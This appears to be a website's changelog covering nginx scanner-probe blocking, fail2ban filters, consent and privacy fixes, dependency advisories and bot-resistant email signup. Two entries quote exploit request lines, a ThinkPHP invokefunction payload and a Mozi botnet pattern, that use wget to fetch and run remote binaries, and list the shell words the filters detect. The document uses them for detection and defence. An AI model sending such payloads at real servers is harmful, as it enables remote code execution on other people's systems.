- Daily 404 reports of 1 and 2 December 2026 (the 1 December list was rebuilt from the access log, the 2 December one came from the report): `/login.action` (a Struts login-page probe), `/livewire/update` and its `/register/...` and `/admin/login/...` variants (the Laravel Livewire RCE entry point), `/CVS/Root`, `/_darcs/prefs/binaries`, `/redfish/v1`, `/ocpp`, `/System/Ping`, and `/vertex-key.json` and `/vertex-credentials.json` (2 December) are dropped as scanner probes; `/rss` and `/atom.xml` redirect to the feed and `/wp-sitemap.xml` to the sitemap. Left alone: `/app-ads.txt`, `/.well-known/adagents.json` and the other `/.well-known/*` files we do not serve, `/files`, `/uploads`, `/admin/login` and `/api/v1` (one-off guesses with no target), MCP/SSE discovery, CMS-style HEAD guesses, the four expected 410s for old `/murphy/*` pages, and the requests from the owner's own address. Web bumped to `3.4.187`; root to `2.6.347`.
- Google Analytics records consented visits again: with the inline `gtag` stub gone from `index.html`, the stub the loader creates pushed an array into `dataLayer`, and Google's command processor reads `arguments` objects, so the script would have downloaded and ignored every command. The stub now pushes `arguments`, and a test pins the form.
- Two more consent fixes from review. The AdSense content-ready listener is no longer one-shot, so a thin page (404) that reports content before the visitor has allowed advertising cannot stop a later page with real content from loading the script. The privacy choices dialog opens in browsers without the dialog element's `showModal` and `close` (Safari before 15.4) by setting its `open` attribute, with CSS that centres it, so those visitors can still choose, change and withdraw.
- The Novus by Pendo agent key is no longer in the source: it is read from `VITE_NOVUS_API_KEY`, which `deploy.yml` fills from the `NOVUS_API_KEY` GitHub secret next to the Sentry DSN, and the agent loads only when it is set (so local, CI and preview builds never load it). This also clears the GitGuardian finding on the moved key. The key still appears in the agent's script address in the production page, as it always has; the secret keeps it out of the repository, not out of the page. Needs the `NOVUS_API_KEY` secret (set) before the next deploy, or the agent is not loaded.
- Updated the dev-tool dependency `minimatch` from 11.0.3 to 11.0.10 (with its dependency `@isaacs/nonrecursive-glob-match` 1.1.0) in the root and backend lockfiles for GHSA-C859-JR93-M5J4, GHSA-CF2H-PXJQ-68XW and GHSA-HQMV-QGP3-JX75, which the pre-push full audit started reporting as high. It is used only by eslint and typescript-eslint, so nothing that ships changes; the production audit was already clean. Only the lockfiles change.
- The privacy page now says what the website really loads. It named Pendo and Google AdSense but not Google Analytics 4 (`G-XG7G6KRP0E`), which sets the `_ga` cookies and receives page views and events, nor Sentry (error and performance reports), and it called Pendo's visitor identifier anonymous and non-persistent when the site stores a random visitor ID in local storage. `shared/content/privacy.md` (also shipped in the iOS and Android apps) now describes each service, what it receives, the cookies and storage it uses, its opt-out where one exists (the Google Analytics browser add-on, Google's Ad Settings, browser controls, and Pendo on request), that the site sets no cookies of its own and does not act on Do Not Track, and the contact address; promises the code does not keep ("strong privacy safeguards") are gone. Privacy page version 1.2.0, last updated 2026-12-01. A new test reads the loading code and fails until the page names each outside service. The cookie names on the page are quoted so the markdown renderer and the repository's markdown formatter cannot read their underscores as emphasis, and a test pins the rendered text. Bumps: root 2.6.341, web 3.4.181, iOS 1.2.16 (build 32), Android 1.2.16 (code 23).
- The home page's structured data now says what its meta description says. The home page's `WebSite` JSON-LD (prerendered, and set again by the app, which also sets the home `CollectionPage`) still described the site as "Explore Murphy's Law history, browse corollaries, and experiment with interactive probability calculators for everyday mishaps." after the meta, Open Graph and Twitter descriptions were rewritten to "Anything that can go wrong, will. Search thousands of Murphy's Laws, read the law of the day, and try the Sod's Law and buttered toast calculators." The prerender (`web/scripts/ssg.ts`, through a new exported `buildHomeWebSiteJsonLd`) now reads `HOME_PAGE_SNIPPET.description` and the app's `SITE_DEFAULT_DESCRIPTION` is defined as that same value, so there is one source, and `web/tests/search-snippets.test.ts` pins the app's JSON-LD and the prerendered one to the meta description. The backend's RSS and Atom feed description is a separate feed text and is unchanged. Bumps to 2.6.340 (root) and 3.4.180 (web).
- A law page no longer says "Reviewed" about text that an assistant wrote and no person has checked. New migration `030_add_assistant_written_markers.sql` adds two optional columns to `law_annotations`, `editorial_assistant_written_at` and `origin_assistant_written_at`, and fills them by exact text (one published law per text, as in 027 and 029): Grey's law, Hanlon's razor, Reilly's law and the inverse law of ninja get both (their explanation, example, origin and sources were written on 2026-12-01), Poe's law and Occam's razor get only the origin one (a person reviewed their explanation and example on 2026-07-21). The line under the editorial note now reads "Reviewed <date>" only when no editorial day is set, and otherwise "Written <date> by an assistant; not yet checked by a person"; the origin section shows the same line under its badge. Setting a column to NULL after a person checks the text flips the label with no code change. `reviewed_at` and every law's content are unchanged. The app and the prerender build both lines in one function (`renderEditorialNoteFooter` in `web/src/utils/law-enrichment.ts`); the API adds the two fields to `editorial` only when set (OpenAPI, SDK types), and a database without the columns still works. The API field `reviewed_at` keeps its name and value, so a client that shows it must check the two new fields first. A source whose address is not https is now shown as plain text on the prerendered page too (the app already did). Bumps: root 2.6.339, backend 2.3.137, web 3.4.179, sdk 0.2.6.
- Let Bingbot and every other crawler that follows the `*` group fetch the law social-card images: `robots.txt` now has `Allow: /api/v1/og/` next to `Disallow: /api/`, because each law's `og:image` and its entry in `image-sitemap.xml` live under `/api/v1/og/law/` and Bing, which has no group of its own, was blocked from all 2,505 of them (Googlebot and Googlebot-Image have their own `Allow: /` groups and were not affected). The rest of `/api/` stays disallowed, and the nginx location that serves the images already has no `noindex` header. Also removed `Sitemap: https://murphys-laws.com/llms.txt`, which is a text file and not a sitemap, so Bing Webmaster Tools and Search Console no longer try to parse it as one. A test pins the Allow line, the Disallow line and the two remaining `Sitemap:` lines. Web bumped to `3.4.177`; root to `2.6.337`.
- Rewrote the search-result title and description of the home page, `/origin-story` and `/murphys-law-vs-sods-law`, the three pages that earn most Search Console impressions (about 15,000 in 28 days) and almost no clicks. Each now answers the query in the description and gives a reason to click, using only what the page already says: the vs page opens with the difference ("Sod's Law vs Murphy's Law: What's the Difference?"), the origin page with who and when (Captain Edward A. Murphy Jr., 1949, Project MX981, 16 accelerometers fitted wrong), and the home page with what only this site has (a searchable archive, the law of the day, the calculators). The three titles are whole titles with no site-name suffix, so they stay under 60 characters. They live in `HOME_PAGE_SNIPPET`, `ORIGIN_STORY_SNIPPET` and `SODS_LAW_VS_MURPHYS_SNIPPET` in `constants.ts`, which the prerender and the app both read (the home page template `index.html` mirrors its constant, and a test pins it), so the app no longer overwrites the prerendered text with different wording; `/origin-story` used to be titled "The Origin of Murphy's Law" in the prerender and "The True Origin of Murphy's Law" in the app, and the home page had two different descriptions. Open Graph and Twitter titles and descriptions follow. `web/tests/search-snippets.test.ts` pins the prerendered title, description and social tags of both articles, the home page template and the app to the same text. Body copy and `shared/content` are unchanged. Bumps web to 3.4.176 and the root to 2.6.336.
- Dropped three more probes from the 404 report: the `$scanner_path` map in `nginx.conf` now answers `/epa/...` (the Citrix NetScaler endpoint-analysis installer, `HEAD /epa/scripts/win/nsepa_setup.exe`), `/sslmgr` and `/c` with anything under it (from a sweep that forged the server's own address as referrer) with a 444. The rule is root-anchored with a segment boundary, so `/category`, `/law/c`, `/sslmgrx` and `?q=epa` still pass. The same report's other 404s stay as they are: `/app-ads.txt` (ads.txt checkers; the site publishes `ads.txt` but no `app-ads.txt`), `/mcp`, `/api/mcp` and `/sse` (MCP crawlers; the MCP server is stdio-only) and `/subscription/confirm?sjcfj=...` (a mangled link with no `token`, answered by the backend). The lockfile also moves `cross-spawn` from 7.0.6 to 7.1.2 (GHSA-ghv9-86vm-4v8m), which the pre-push production audit reported as critical, and `glob` from 13.0.6 to 13.0.7 (picked up by `npm audit fix`). Tests now also pin `/categories` and `/calculator/...` as passing. Web bumped to `3.4.174`; root to `2.6.333`.
- Hardened the daily report charts after a review. A history file that cannot be parsed is moved aside to `<file>.corrupt` and logged, instead of being overwritten by the next write. A history file that cannot be written no longer costs the email its charts. Each backfill source (performance CSV, nginx logs, backup files) fails and logs on its own, with the shell's stderr, signal or code in the log. A failed SSH or fail2ban check is no longer stored as a real 0. A chart that cannot be drawn is logged once and the footnote says how many. A stacked column is trimmed so it never passes the plot height, and the top-address chart starts its dates at the first bar it draws. Tests read the performance, backup and nginx paths from `REPORT_PERFORMANCE_DIR`, `REPORT_BACKUP_DIR` and `NGINX_ACCESS_LOG` so they do not depend on the host. Backend bumped to `2.3.133`; root to `2.6.334`.
- Fixed three problems in the daily report charts found in review. The design conformance check failed because `report-charts.ts` holds inline email styles, so it joins `render-daily-report.ts` on the inline-CSS allowlist. When several sources (performance CSV, nginx logs, backup file names) held the same day, only the last one was kept; they are now joined field by field. An address missing from a day's list of busiest addresses was drawn as zero requests; it is now unknown (a pale slot), since the lists hold only the top 10 or 20.
- Updated `cross-spawn` from 7.0.6 to 7.1.2 in the root lockfile (eslint and the MCP SDK use it) after a new critical advisory (GHSA-ghv9-86vm-4v8m, command injection when spawning batch files on Windows) failed the pre-push production audit. Lockfile only: no code or version change beyond the bumps of the charts entry above.
- Fixed a flaky health monitor test: the deploy marker boundary case built a marker 899 seconds old and expected it to be honored, but when the clock ticked over a second before the script read it, the marker was 900 seconds old, counted as stale and failed the Backend CI run for the `/feed` redirect commit. It now uses a marker 890 seconds old; the case at exactly 900 seconds is unchanged and still pins the limit. Test only: no behavior change. Backend bumped to `2.3.130`; root to `2.6.331`.
- Dropped more probe families from the 404 report: the `$scanner_path` map in `nginx.conf` now answers appliance and framework guesses from one sweep (`/+webvpn+/index.html`, `/vpn/...`, `/weblogin/...`, `/pbxapi/...`, `/ui/vropspluginui/...`, `/faspex`), Magento's `/magento_version`, a `/rest/v0/...` API guess, and a `.php` path with a trailing encoded space (`/buran/login.php%20`) with a 444. Root-anchored with a segment boundary, so `/law/vpn`, `/vpnx` and `?q=faspex` still pass. Left alone on purpose: the careers and jobs path sweep (`/careers`, `/jobs`, ...), the ad-supply-chain files (`/app-ads.txt`, `/sellers.json`), `/.well-known/` agent and MCP discovery files, the random-string probes from Censys, and the legacy `/img/*.gif` files (restore or ignore is a product call). Web bumped to `3.4.173`; root to `2.6.330`.
- Redirected `/feed` to the feed at `/api/v1/feed.rss` with a 301, next to `/rss.xml` and the FeedBurner path. Feed readers and crawlers guess `/feed` by convention, and it was a 404 because the feed is served by the API. The rule is an exact match: `/feed/` reaches it in two hops through the trailing-slash rewrite, while longer paths such as `/feeds` or `/feed/x` are not affected. Web bumped to `3.4.172`; root to `2.6.329`.
- The law page now sends `law_not_found` only for a law that is missing (the API answers 404, or the ID can't name a law). Any other failure (a refused request, a server error, a timeout, a network failure or a non-JSON answer) goes to a new `law_load_failed` event with the same properties (`failure_reason`, `http_status`, `is_retry`, `referrer_domain`, and `showed_prerendered_law` when the visitor kept the law that came with the page). Before, every load failure was counted as `law_not_found`, so a dashboard card reading "visitors shown the law not found screen" also counted visitors who kept the law on screen under a Try Again notice, and made refused requests look like broken links. What visitors see is unchanged. `law_load_failed` is a new Track Event name for Pendo to pick up. Web bumped to `3.4.171`; root to `2.6.328`.
- A search on Browse that finds nothing now shows the top voted laws under the empty state ("Try one of these laws instead"), so a visitor whose search missed still has a law one step away. The Top Voted, Trending and Recently Added widgets stay hidden while a search is active, so the empty state was a dead end with only "Clear filters" and "Submit a Law". The suggestions sit outside the results list, so opening one is not reported as `search_result_opened`. If Top Voted fails or returns nothing, the empty state shows as before. A new search removes the old suggestion cards from the page instead of only hiding them. Web bumped to `3.4.170`; root to `2.6.327`.
- A multi-word search now lists the laws that hold the exact phrase first, then the laws that hold all the typed words, then the laws that hold only some of them. The search still links the words with OR (each as a prefix), so it finds the same laws as before, but a header search for `buttered toast` used to put a law that says "toast" three times ahead of the one that says "buttered toast". Only the `relevance` sort over the full-text index changes; a one-word search and the LIKE fallback rank as before. Backend bumped to `2.3.128`; root to `2.6.326`.
- Redirected `/rss.xml` to the feed at `/api/v1/feed.rss` with a 301, next to the FeedBurner path `/rss/murphys-laws.rss` already redirected there. Feed readers and crawlers guess `/rss.xml` by convention, and it was a 404 because the feed is served by the API. An earlier entry listed it as left alone; this reverses that. `/feed` and other feed guesses are still left as they are. Web bumped to `3.4.169`; root to `2.6.325`.
- Redirected `/null` and `/law/null` to the home page. Meta's crawlers (`meta-externalagent`, `meta-webindexer`) asked for them a few times a day from law pages and `/favorites`; a check of the live pages (links, and a click on every navigation element) found no link to either path, so the likely source is a null URL value in page script or data that the crawler turns into a relative link. They were 404s; not blocked, since a ban would feed fail2ban for a crawler. Removed the `TODO.md` item that tracked them. Web bumped to `3.4.168`; root to `2.6.324`.
- Dropped more probe families from the 404 report: the `$scanner_path` map in `nginx.conf` now answers build, CI and deploy-config file guesses (`/ansible.cfg`, `/aws.sh`, `/backup.sh`, `/build.sh`, `/babel.config.js`, `/behat.yml`, `/bower.json`, `/Cakefile`, the Azure and Bitbucket pipeline files, `/azuredeploy.json`, `/awsconfiguration.json`, `/ci/phpci.yml`), Magento and Pimcore config under `/app/config` and `/app/etc`, JSON backup dumps under `/backup/`, the Craft and Clockwork debug panels, GitLab, GitHub, Bitbucket and GitHub Enterprise API sweeps (`/api/v3`, `/api/v4`, `/rest/api`, `/rest/keys`, `/setup/api`, `/stafftools`, `/explore/...`), Grafana, Prometheus, Canal and crypto-wallet API guesses under `/api`, account-page guesses (`/account/login`, `/auth/login`, `/customer/account/login`, `/user/sign_up`, `/entrar`), proxy-panel theme assets, `/reconx-<hex>` probes and a Cacti and network-monitoring sweep with a 444. All are anchored so `/law/build-sh-tips`, `/backup/restore`, `/api/v1/laws` and `?q=cacti` still pass. Left alone: `/signin`, `/sign-in`, `/signup`, `/sign-up` and `/register` (good-faith crawlers ask for them), `/stats` (could become a page), `/app-ads.txt`, `/sellers.json`, the MCP, A2A and `llms.txt` discovery guesses, `/feed` and `/rss.xml`, the random-token paths from Censys and other scanners, and the legacy `/img/*.gif` images that `/murphy/about.html` and `/murphy/links.html` still reference (not in the repo or its history; the owner decides whether to restore them). `/null` and `/law/null` are covered by open PR #431. Web bumped to `3.4.167`; root to `2.6.323`.
- Restyled the "Explore nearby" links (category pages) and the related-link lists on law and calculator pages. The `internal-link-list` class had no CSS, so they showed as a bulleted list of default blue links. Rows with a description are now link tiles on a responsive grid, built from existing tokens: surface fill (dark surface and link tokens in dark mode), 1px border, `rounded-xl`, a semibold label with a muted description and an always-visible arrow, link-coloured border on hover and keyboard focus, label underlined on hover and focus only (the whole-item link rule; high-contrast mode underlines it at rest) and kept in the foreground colour in every link state in dark mode, dimmed when pressed, no motion under `prefers-reduced-motion`. Label-only lists (the crawlable law index) stay plain links in a responsive grid. Markup is unchanged. The decorative arrow ignores pointer events so a click on it reaches the tile link. Web bumped to `3.4.166`; root to `2.6.322`.
- Dropped front-end bundle and source-map guesses from the 404 report: the `$scanner_path` map in `nginx.conf` now answers `/main.js`, `/app.js`, `/index.js`, `/bundle.js`, `/vendor.js` (each also with `.map`) and `/static/js/...` with a 444. One address asked for twelve such names in two minutes with a different browser agent each time. The real bundles are hashed files under `/assets/`, which the pattern does not touch, and it is root-anchored, so `/law/main.js` and `?q=main.js` still pass. Redirected `/favicon` to `/favicon.ico` and the iOS `160x160` Apple icons (`/apple-touch-icon-160x160.png` and its precomposed twin) to `/apple-touch-icon.png`, next to the sizes already redirected. Left alone: `/null` and `/law/null` (Meta's crawlers request them from law pages and `/favorites`, but no link with that target appears in the rendered pages, so the source is still unknown; tracked in `TODO.md`), the MCP and agent-discovery paths, `/app-ads.txt`, the legacy `/img` gifs requested from `/murphy/about.html` copies, `/admin/init`, `/products.json` and the single-hit guesses. Web bumped to `3.4.164`; backend to `2.3.126`; root to `2.6.320`.
- Law text on law cards is no longer underlined at rest. The resting underline added on 2026-11-11 (#299) underlined whole sentences, which read as noise and broke the design system's rule that whole-item links (the law text, the category card) underline only on hover and keyboard focus; `web/DESIGN.md` now says so. The static build keeps the `law-card-link` class, so its cards behave the same. Touch visitors lose that resting cue on most card surfaces (only the category page keeps its "Read the full law" link), and high-contrast mode still underlines law text; a touch cue is left as a separate design decision. Web bumped to `3.4.162`; root to `2.6.318`.
- Dropped more probe families from the 404 report: the `$scanner_path` map in `nginx.conf` now answers `.tgz` site-backup guesses (`/html.tgz`, `/public_html.tgz`, `/murphys-laws.tgz`, `/mail.tgz`, `/backup.tgz`), the Tomcat Manager console (`/manager/html`), ConnectWise ScreenConnect installer probes (`/Bin/ScreenConnect.ClientSetup.msi`) and shop and account guesses (`/registration`, `/cart`, `/basket`, `/product`, `/my-account/register`, `/customer/account/create`) with a 444. All are anchored so `/manager`, `/law/cart` and `?q=cart` still pass. Left alone: `/signup`, `/sign-up` and `/register` (good-faith crawlers ask for them and the tests pin them as real 404s), the MCP and A2A discovery paths, `/app-ads.txt`, the security.txt-style paths, `/null` and `/law/null`, `/api`, the legacy `/css` and `/img` files (listed in the PR for a decision) and `/admin/index.html`, which sits next to the real `/admin` sign-in. Web bumped to `3.4.163`; root to `2.6.319`.
- Tightened the tests for the 404 rules below: `/sslvpn?x=1`, `/rest/applinks` and `/rest/applinks?x=1` are now block cases, so the `?` branch of the new pattern is pinned; `/core/other`, `/rest/applinksx` and `/sslvpn-portal` are must-pass cases; and `/security/` has its own two-hop test (trailing-slash rewrite, then the exact redirect). Web bumped to `3.4.158`; root to `2.6.311`.
- Dropped three more probe families from the 404 report: the `$scanner_path` map in `nginx.conf` now answers `/sslvpn/...` (the SSL-VPN portal scripts, `/sslvpn/js/login.js?q=000...`), `/rest/applinks/...` (the Atlassian Application Links manifest) and `/core/static/...` (a generic CMS/framework asset guess, next to `/core/modules/`) with a 444, each root-anchored so `/sslvpnx`, `/law/sslvpn` and `?q=sslvpn` still pass. A bare `/security` (asked for by crawlers, a bug-bounty collector among them) is redirected to `/.well-known/security.txt`, as `/security.txt` already is. Left as they are: `/app-ads.txt` (ad-supply-chain crawlers; the apps carry no ads), `/.well-known/agent.json`, `/api/mcp` and `/sse` (AI-agent and MCP discovery crawlers; the server is stdio-only), `/%0A` (one request, most likely a pasted link with a trailing newline) and `/assets/js/fuck.js` (one request; `/assets/` holds the real bundles, so it cannot be blocked). Web bumped to `3.4.157`; root to `2.6.310`.
- The home page signup for the daily email no longer lets bots mail strangers a confirmation. A week of SMTP2GO spam reports traced to five addresses that were `pending` and never confirmed: a bot with rotating addresses, a faked `Referer` and ancient browser strings posts other people's addresses to `/api/v1/subscriptions` about once an hour (420 unconfirmed rows against 1 confirmed), and each post made us send the address a confirmation email. Now: (1) the form fetches a one-time token from the new `GET /api/v1/subscriptions/token` when it appears and sends it back with the address; the server signs it (HMAC, nothing stored when issued), accepts it once, and only after 3 seconds and within 2 hours; a rejected token makes the form fetch another, wait 3.5 seconds after it arrives and retry once (`SUBSCRIPTION_FORM_SECRET` keeps tokens valid across restarts; without it a restart just costs that retry). (2) A hidden `website` trap field: a post that fills it gets the usual 202 and nothing is sent. (3) An unconfirmed or unsubscribed address gets at most two confirmation emails and then waits 14 days from the last one, whatever the requests look like (the 10-minute cooldown alone still allowed about 144 a day); confirming resets the count. (4) A new `email_suppressions` table (migration 025) lists addresses that must never be mailed again, such as spam reporters: `subscribe()` answers the usual 202 for them without sending, the daily list skips them, and the entry outlives the subscription row. `npm run email:suppress -- <address> "<reason>"` (backend) records one; nothing records them automatically. The silent 202 outcomes are logged without the address, and the form's confirmation message tells a visitor who is not getting the email to check the spam folder. (5) The daily email script first deletes addresses that never confirmed and were last mailed more than 14 days ago; a failure there is logged and the send goes on. The sanitized database copy empties the new table with the other private ones. Tests cover the token service, each controller branch, the limit, suppression, the purge and the web form's trap field and retry. Backend bumped to `2.3.122`; web to `3.4.159`; root to `2.6.313`.
- Removed `web/public/_redirects`. It is a Netlify/Cloudflare Pages file (a www-to-apex redirect) that nginx never reads, since `nginx.conf` already does that redirect, yet the build copied it to `dist/` and the site served it at `/_redirects` as `application/octet-stream`. Updated the `triage-404s` skill, which mentioned it. `prune-stale-assets.mjs` still lists `_redirects` among the root files it scans for asset names; that matches nothing now and is harmless. Web bumped to `3.4.154`; root to `2.6.304`.
- Fixed the content types of two kinds of response. `/manifest.webmanifest` went out as `application/octet-stream` (nginx 1.24's `mime.types` has no `.webmanifest` entry), so a browser downloaded it instead of showing it, and Chrome blocked that download as insecure when the URL was typed without `https://` and so started on `http://` (the 301 to HTTPS counts as an insecure hop). The manifest location in `nginx.conf` now sets `default_type application/manifest+json` (not a location-level `types { ... }` map, which would replace the whole inherited map and drop the mappings of `robots.txt` and the sitemaps), and the manifest is gzipped now that its type matches `gzip_types`. Plain-text files and sitemaps (and, on nginx 1.24, scripts) went out with no charset although `llms.txt`, `llms-full.txt` and `robots.txt` hold non-ASCII characters, so a browser that guessed could show mojibake; the server block now has `charset utf-8;`, which nginx adds only to its default `charset_types` and only where the response has none (a proxied API response keeps its own). Installing the PWA was unaffected, since browsers read the manifest by URL whatever its type. Two tests in `nginx-performance.test.ts` pin both. HSTS and the `application/javascript` type (`text/javascript` is the standard one since RFC 9239) are left as they are. Web bumped to `3.4.153`; root to `2.6.303`.
- The `nginx-scanner` fail2ban filter now counts a 400 for a request line with a raw space inside the URL followed by a quote (single, or double as `\x22` in the log), a backtick, or a shell word and a space and anything but `HTTP/`: the ThinkPHP `invokefunction` exploit (`GET /index.php?s=/index/%5Cthink%5Capp/invokefunction&...&vars[1][]= 'wget -q http://.../kaizen.x86_64 -O /tmp/.k||...'`) and similar router-exploit payloads. nginx cannot parse such a line and answers 400 before the `$scanner_path` map can return 444, so these hits reached `access.log` only and never counted as a strike (`196.251.121.142` sent two of them, plus netgear `setup.cgi`, OpenWrt `luci` and `ViewLog.asp` probes that were dropped with 444, and was not banned until by hand). A raw space in an ordinary URL (`GET /search?q=a b HTTP/1.1`) and a shell word that ends the URL are still left alone. `nginx-scanner-defense.test.ts` pins each shell word, the near misses, both quote forms, padded spaces, other statuses and methods, and the two accepted false positives. Web bumped to `3.4.156`; root to `2.6.306`.
- Dropped the Microsoft Exchange probes `/autodiscover/autodiscover.xml` and `/ews/exchange.asmx` (and `/autodiscover/autodiscover.json`, `/ews/services.asmx`, with or without a trailing `/...` or query) from the 404 report: the `$scanner_path` map in `nginx.conf` now answers them with a 444. Redirected the old-site URL `/old/murphy/murphy-toddler.htm` (Petal Search) to `/category/murphys-toddlers-laws`, as `/murphy/murphy-toddler.htm` already is. The `nginx-scanner` fail2ban filter also counts a 400 for a request line whose first word has no space and contains `;wget%20`, `;curl%20`, `;chmod%20` or `;sh%20` (the Mozi botnet's `27;wget%20http://...;chmod%20777%20...`). Checked against the other reported rows: `/app-ads.txt`, two stale hashed bundles under `/assets/` and the Censys random paths are correct 404s and stay as they are. The percent sign in that filter pattern is written `%%`, as fail2ban's config reader requires (a single `%` stops the jail from loading); a test pins it. Web bumped to `3.4.150`; root to `2.6.299`.
- Dropped the Python source-file guess `/constants.py` (and `/LLM_backup/constants.py`) from the 404 report: `constants.py` joins `settings.py` and `manage.py` in the build-file pattern of the `$scanner_path` map in `nginx.conf`, so it is answered with a 444. The same report's other 404s stay as they are: `/__pools` (one address, three hits, no known probe family), `/app-ads.txt`, `/meta.json` and `/.well-known/ucp` (Meta, ad-supply-chain and Chrome prefetch crawlers) and the four Censys random paths are correct 404s, and the two 410s are the intended answer for retired `/murphy/` pages. Web bumped to `3.4.151`; root to `2.6.301`.

### Changed
- The language hubs (`/fr` and the other seven) list their articles in groups with a heading each, in one order defined once in `shared/i18n/hub-groups.ts` for every language: Guides (the origin story, why the law feels true, Sod's law, Crane's law, project management), Examples (`/examples`, then its four topic pages), Collections of laws (best, funniest, about work, about technology), the link to the English archive, then About (about, developers, contact, privacy, terms) as a plain list of links. Before, the order was the order of `CONTENT_PAGES` with four pages moved last, so developer docs sat among the articles, the topic pages were far from `/examples` and the legal pages looked like articles. A group with no page in a language shows nothing, and a translated page that no group lists fails the build. Two new interface strings, `hub.group_guides` and `hub.group_collections`, are in `chrome.en.json` and the eight `chrome.json` files, drafted for the native readers to check (the Examples and About headings reuse `nav.examples` and `footer.about`); `hub.articles_heading` is removed. No article title or description changes. Bump: root 2.8.8, web 3.6.5.
- Hid two more self-identifying crawlers from the daily report's suspicious user agents (TrainingDataFoundationBot, which links its Hugging Face dataset page, and ElevenLabsDatasetResearch, which links elevenlabs.io and says it makes one request per second) by adding `trainingdatafoundationbot` and `elevenlabsdatasetresearch` to `KNOWN_BOT_REGEX`. This only hides them; nothing is blocked. ElevenLabsDatasetResearch has no `bot`, `crawler` or `spider` in it, so it only reached the report through its `/robots.txt` request, like facebookexternalhit. Left listed: the Palo Alto Cortex Xpanse scanner (a scanner), researchbot (a generic name with only a small site as owner), PlumBot (`+staging`, no owner), TestUserAgent (possibly the owner's own test), python-httpx (a generic HTTP client), and the browser-like agents (Safari 8 `(Gort)`, QIHU 360EE), which only reach the report through a `/robots.txt` request. Backend bumped to `2.3.141`; root to `2.6.352`.
- Tracked the `GET /category/null` requests from the 404 report in `TODO.md`: a crawler reaches that path from our own category pages and the link's source is not found yet. Documentation only, so no version bump.
- Shorter search snippets for the pages that earn the most impressions, from Search Console's mobile click-through gap (issue #453; phones show about 120 characters of a description). A law page's meta description is now the law's own text, cut at a word to at most 120 characters, instead of up to 155 followed by "A Murphy's Law from the X category." (1,674 of the 2,465 prerendered law descriptions carried that tail and 1,515 were over 120 characters); a law with a short text now has a short description instead of boilerplate, and the code that padded it is gone. `buildLawSeo` is shared, so the app's router and the backend's pages for laws published after the last build change the same way; a law whose text is shared by another still gets "(Law #id)" inside the 120 (44 of the 2,465 now, up from 10, because the shorter cut makes more first 117 characters match), and a text that is only a heading ending in a colon loses the colon. The `/examples` description (prerender and app) is 113 characters instead of 143 and keeps "anything that can go wrong, will go wrong". Law titles keep their 60-character limit: they are cut by width on a phone, not at a character count, and 1,424 of them would be cut again for no known gain. Measure with a Search Console export by device 28 days after the deploy. Bumps: root 2.6.348, web 3.4.188, backend 2.3.140.
- Footer links are 44px tall, the design contract's target size (`footer .footer-nav a` gets `display: inline-flex` and `min-height: var(--component-control-min-size)`), which also clears the WCAG 2.2 24px "target size" minimum Lighthouse reports on a phone: the seven links (About, Privacy Policy, Privacy choices, Terms of Service, Contact, Developers, RSS Feed) were 17px tall, on every page because the footer is shared. Their text and the spacing between rows are unchanged, so the footer is taller by the difference. Lighthouse accessibility on `/law/10` and `/browse` at 375px goes from 96 and 97 to 100, and `color-contrast` already passes on `/`, `/browse` and `/law/10`, so it needed no change. The vote buttons' accessible name ("Upvote this law") does not contain their visible count, which Lighthouse reports as `label-content-name-mismatch`; it is not changed here because five renderers build those buttons. Bumps: root 2.6.349, web 3.4.189.
- Hid three more self-identifying crawlers from the daily report's suspicious user agents (ZoomInfo's ZoominfoBot, Google's AdsBot-Google and host.io's hostio-bot) by adding `zoominfobot`, `adsbot-google` and `hostio-bot` to `KNOWN_BOT_REGEX`. This only hides them; nothing is blocked. Left listed: the Palo Alto Cortex Xpanse scanner and ModatScanner (scanners by name), HaloBot (no owner page), and the browser-like agents (Chrome on a Mac, iPhone Safari, Firefox on Ubuntu), which only reach the report through a `/robots.txt` request. Backend bumped to `2.3.139`; root to `2.6.347`.
- Hid two more self-identifying crawlers from the daily report's suspicious user agents (WOXABot and ArnorBot, each with an info URL in its User-Agent and a `/robots.txt` fetch first) by adding them to `KNOWN_BOT_REGEX`. This only hides them; nothing is blocked. The Palo Alto Cortex Xpanse scanner and FlowIQLabsBot (its info URL says `scanning-info`) stay listed as scanners, SecureAIBot stays listed as unknown (a bare domain, no owner page found), and the browser-like agents (Chrome 108 on a Mac, Safari 8 `(Gort)`), `ips-agent`, LinkChecker and `expo9` stay listed because they only reach the report through a `/robots.txt` request. Also updated `cross-spawn` in the root `package-lock.json` (`npm audit fix`) past GHSA-ghv9-86vm-4v8m, a critical advisory published after the last push that made the pre-push production audit fail; no `package.json` change. Backend bumped to `2.3.131`; root to `2.6.332`.
- Hid seven more self-identifying crawlers from the daily report's suspicious user agents by adding `webxtrendbot`, `amazon-advertising-ad-standards-bot`, `ant-html` (Kuaishou), `saferinstitutebot`, `surdotlybot`, `desearchbot` and `ezoicbot` to `KNOWN_BOT_REGEX`. This only hides them; nothing is blocked. Left listed: HaloBot, WebCrawler, OKX-dolphin-crawler (no owner page) and OrionScan (a scanner). Backend bumped to `2.3.129`; root to `2.6.330`.
- Browse result cards now show the "Read the full law" link that category pages already show ("See the law this corollary belongs to" on a corollary), so a visitor who reads a whole law on the card can see there is more to open. A click on it is reported as `search_result_opened` with `open_method: 'law_page_cue'`, apart from the title link, as on category pages. The sidebar widgets are unchanged. `browse.test.ts` covers the link and its event.
- Hid ten more self-identifying crawlers from the daily report's suspicious user agents (Microsoft's AzureAI-SearchBot, FowlguardBot, CorexResearchBot, FindlingBot, PathfinderSpider, ThreadSearch, ViralPurpleCowBot, SofyaBot, MagnumBot and ApcosysBot) by adding them to `KNOWN_BOT_REGEX`. This only hides them; nothing is blocked. The scanners (Palo Alto Cortex Xpanse, Taktikal-Scanner, ModatScanner, InternetData.io, FlowIQLabsBot, kx360-lane-a-widescan) and the unknowns (fresh-domain-watch, which gives only an opt-out mailto address; StyxSearchBot; the generic `WebCrawler/1.0`) stay listed. Backend bumped to `2.3.127`; root to `2.6.323`.
- Hid four more self-identifying crawlers from the daily report's suspicious user agents (DataForSeoBot, YandexRenderResourcesBot, VelenPublicWebCrawler and KosiceEventsBot) by adding them to `KNOWN_BOT_REGEX`. This only hides them; nothing is blocked. The scanners (Palo Alto Cortex Xpanse, ModatScanner, Taktikal-Scanner, research-scanner) and the unknowns (StyxSearchBot, whose info URL is a bare IP; Lightpanda; CHPBot; ant-html; NetAPI; 360Spider; the generic `WebCrawler/1.0`) stay listed. Backend bumped to `2.3.126`; root to `2.6.320`.
